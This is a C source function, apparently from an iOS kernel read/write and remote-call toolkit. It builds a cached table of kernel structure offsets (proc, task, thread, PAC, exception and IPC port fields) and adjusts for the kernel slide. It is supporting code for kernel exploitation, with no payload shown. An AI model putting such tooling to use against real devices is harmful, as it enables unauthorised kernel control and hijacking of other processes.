const KRWDuoRemoteCallOffsets *KRWDuoRemoteCallOffsetsEffective(void) {
    const KRWDuoRemoteCallOffsets *base =
        KRWDuoRemoteCallOffsetsForCurrentTarget();
    if (!base) return NULL;

    static pthread_mutex_t lock = PTHREAD_MUTEX_INITIALIZER;
    static KRWDuoRemoteCallOffsets effective;
    static KRWDuoRemoteCallTarget cachedTarget;
    static BOOL copied;
    pthread_mutex_lock(&lock);
    KRWDuoRemoteCallTarget target = KRWDuoRemoteCallCurrentTarget();
    if (!copied || cachedTarget != target) {
        effective = *base;
        cachedTarget = target;
        copied = YES;
    }
    const RCDemoLayout *layout = RCDemoCurrentLayout();
    if (layout && (layout->kernel_va_bits == 39 ||
                   layout->kernel_va_bits == 42)) {
        // The legacy table stores unslid addresses; its readers add the boot
        // slide themselves. The live resolver returns a runtime address.
        KRWInfo info = krw_info();
        if (layout->pid_hash_descriptor > info.kernelSlide) {
            effective.pid_hash_descriptor =
                layout->pid_hash_descriptor - info.kernelSlide;
        }
        effective.proc_list_next = layout->proc_list_next;
        effective.proc_ro = layout->proc_ro;
        effective.proc_pid = layout->proc_pid;
        effective.proc_name = layout->proc_name_count
            ? layout->proc_name[0] : effective.proc_name;
        effective.proc_pid_hash_link = layout->proc_pid_hash_link;
        effective.proc_ro_task = layout->proc_ro_task;
        if (layout->self_proc && layout->self_task > layout->self_proc) {
            uint64_t delta = layout->self_task - layout->self_proc;
            if (delta <= UINT32_MAX) {
                effective.proc_task = (uint32_t)delta;
            }
        }
        effective.task_threads = layout->task_threads;
        effective.task_itk_space = layout->task_itk_space;
        effective.task_exc_guard = layout->task_exc_guard;
        if (layout->task_shared_region_slide != 0) {
            effective.task_shared_region_slide =
                layout->task_shared_region_slide;
        }
        effective.thread_task_threads = layout->thread_task_threads;
        effective.thread_t_tro = layout->thread_t_tro;
        effective.thread_options = layout->thread_options;
        effective.thread_machine_flags = layout->thread_machine_flags;
        effective.thread_machine_kstackptr =
            layout->thread_machine_kstackptr;
        // Upstream deliberately leaves these zero on 39-bit kernels, where
        // the legacy table's values remain authoritative.
        if (layout->thread_rop_pid != 0) {
            effective.thread_rop_pid = layout->thread_rop_pid;
        }
        if (layout->thread_jop_pid != 0) {
            effective.thread_jop_pid = layout->thread_jop_pid;
        }
        effective.thread_mutex_lck_mtx_data =
            layout->thread_mutex_lck_mtx_data;
        effective.thread_ctid = layout->thread_ctid;
        effective.thread_mach_exc_os_reason =
            layout->thread_mach_exc_os_reason;
        effective.thread_mach_exc_type =
            layout->thread_mach_exc_type;
        effective.thread_mach_exc_code =
            layout->thread_mach_exc_code;
        effective.thread_mach_exc_subcode =
            layout->thread_mach_exc_subcode;
        effective.thread_ipc_active = layout->thread_ipc_active;
        effective.thread_ast = layout->thread_ast;
        effective.thread_ro_owner = layout->thread_ro_owner;
        effective.thread_ro_proc = layout->thread_ro_proc;
        effective.thread_ro_task = layout->thread_ro_task;
        effective.thread_ro_exc_actions =
            layout->thread_ro_exc_actions;
        effective.exception_action_size =
            layout->exception_action_size;
        effective.tro_lock_return = layout->tro_lock_return;
        effective.tro_spill_from_fp = layout->tro_spill_from_fp;
        effective.arm_kernel_saved_state_sp =
            layout->arm_kernel_saved_state_sp;
        effective.ipc_space_table = layout->ipc_space_table;
        effective.ipc_entry_object = layout->ipc_entry_object;
        effective.ipc_entry_size = layout->ipc_entry_size;
        effective.ipc_port_kobject = layout->ipc_port_kobject;
    }
    pthread_mutex_unlock(&lock);
    return &effective;
}
